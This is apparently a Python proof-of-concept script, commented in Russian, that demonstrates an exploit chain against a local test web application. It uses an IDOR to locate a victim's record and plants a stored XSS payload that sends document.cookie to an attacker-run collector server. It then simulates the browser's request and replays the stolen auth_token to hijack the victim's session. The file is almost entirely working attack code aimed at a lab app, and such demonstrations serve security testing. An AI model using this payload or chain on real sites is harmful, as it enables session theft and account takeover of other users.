"""
script3.py — демонстрация stored XSS с последующим угоном сессии.

Скрипт записывает <script> в чужую заметку через IDOR из script2.py,
проверяет, что /leaderboard отдаёт его без экранирования, и поднимает
мини-сервер на порту 8765 в роли коллектора.

Поскольку requests не исполняет JavaScript, шаг «браузер жертвы выполнил
script» в выводе помечен как симуляция: HTTP-запрос к коллектору совпадает
с тем, что ушёл бы из настоящего <script>. Полученный токен подставляется
в cookie новой сессии — так проверяется угон.
"""

import http.server
import random
import string
import threading
import time
from urllib.parse import urlparse, parse_qs

import requests

BASE_URL = "http://127.0.0.1:5000"
COLLECTOR_PORT = 8765
ID_RANGE = 60

_stolen = {}


def rand_suffix(n=6):
    return "".join(random.choices(string.ascii_lowercase + string.digits, k=n))


class _CollectorHandler(http.server.BaseHTTPRequestHandler):
    """Мини-сервер 'атакующего', принимающий ворованные cookie."""

    def do_GET(self):
        if self.path.startswith("/steal"):
            token = parse_qs(urlparse(self.path).query).get("c", [None])[0]
            if token:
                _stolen["auth_token"] = token
                print(f"[+] коллектор атакующего поймал cookie: {token}")
        self.send_response(204)
        self.end_headers()

    def log_message(self, *a):
        pass


def main():
    try:
        requests.get(BASE_URL, timeout=2)
    except requests.RequestException:
        print(f"[!] не могу достучаться до {BASE_URL} — сначала запусти app.py")
        return

    print("=== Stored XSS -> угон сессии ===")

    server = http.server.HTTPServer(("127.0.0.1", COLLECTOR_PORT), _CollectorHandler)
    threading.Thread(target=server.serve_forever, daemon=True).start()
    collector_url = f"http://127.0.0.1:{COLLECTOR_PORT}/steal"

    vuser = f"xss_victim_{rand_suffix()}"
    v = requests.Session()
    v.post(f"{BASE_URL}/register", data={"username": vuser, "password": "VictimPass123!"})
    v.post(f"{BASE_URL}/login", data={"username": vuser, "password": "VictimPass123!"})
    v.post(f"{BASE_URL}/track", data={"nickname": "xss-target"})
    victim_token = v.cookies.get("auth_token")
    print(f"[+] 'жертва' {vuser} залогинена (её auth_token атакующему пока не известен)")

    pid = None
    for candidate in range(1, ID_RANGE):
        rp = requests.get(f"{BASE_URL}/player/{candidate}")
        if rp.status_code == 200 and "xss-target" in rp.text:
            pid = candidate
            break
    if pid is None:
        print("[-] запись жертвы не найдена")
        server.shutdown()
        return

    payload = f"<script>fetch('{collector_url}?c='+document.cookie)</script>"
    requests.post(f"{BASE_URL}/player/{pid}/note", data={"note": payload})
    print(f"[+] через IDOR payload записан в заметку жертвы (id={pid})")

    r = requests.get(f"{BASE_URL}/leaderboard")
    if payload not in r.text:
        print("[-] payload экранирован на выходе — приложение, похоже, уже пропатчено")
        server.shutdown()
        return
    print("[+] УЯЗВИМО: лидерборд отдаёт payload БЕЗ экранирования —")
    print("    у любого посетителя страницы он реально выполнится в браузере.")

    print("[*] у requests нет JS-движка, поэтому симулируем, что сделал бы браузер")
    print("    жертвы, выполнив этот <script>: он обратился бы к коллектору со")
    print("    своим document.cookie.")
    requests.get(collector_url, params={"c": f"auth_token={victim_token}"})
    time.sleep(0.3)
    server.shutdown()

    if "auth_token" in _stolen:
        stolen_token = _stolen["auth_token"].split("=", 1)[-1]
        hijack = requests.Session()
        hijack.cookies.set("auth_token", stolen_token)
        rd = hijack.get(f"{BASE_URL}/dashboard")
        if "xss-target" in rd.text:
            print(f"[+] УЯЗВИМО: зашли в /dashboard как {vuser}, не зная её пароля — сессия угнана.")
        else:
            print("[-] не удалось зайти с украденным токеном")
    else:
        print("[-] коллектор не получил cookie")


if __name__ == "__main__":
    main()
